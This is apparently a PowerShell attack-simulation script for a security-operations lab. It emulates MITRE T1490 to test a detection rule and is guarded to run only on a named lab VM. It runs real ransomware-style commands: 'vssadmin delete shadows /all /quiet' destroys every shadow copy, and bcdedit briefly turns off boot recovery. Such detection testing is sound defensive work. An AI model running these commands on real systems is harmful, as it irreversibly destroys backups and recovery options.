<#
.SYNOPSIS
  Deletes volume shadow copies and turns off boot recovery, then restores recovery.
  MITRE ATT&CK T1490 | Detection rule SOC-011

.NOTES
  LAB VM ONLY. Run as Administrator. Use -Cleanup to undo.
  Atomic Red Team equivalent: Invoke-AtomicTest T1490 -ShowDetailsBrief
#>
[CmdletBinding()]
param([switch]$Cleanup)
$ErrorActionPreference = 'Continue'

# Safety guard: these scripts perform real attack techniques. They only run on the lab VM.
if ($env:COMPUTERNAME -ne 'SOCLAB-WIN01' -and $env:SOCLAB_ALLOW_SIMULATION -ne 'I-OWN-THIS-LAB-VM') {
    throw "Refusing to run: this is not the lab VM (SOCLAB-WIN01). Never run attack simulations on a machine you do not own."
}
# A common ransomware step. Only run on the lab VM.
if ($Cleanup) {
    bcdedit.exe /set "{default}" recoveryenabled yes
    return
}
vssadmin.exe delete shadows /all /quiet
bcdedit.exe /set "{default}" recoveryenabled no
Start-Sleep -Seconds 5
bcdedit.exe /set "{default}" recoveryenabled yes
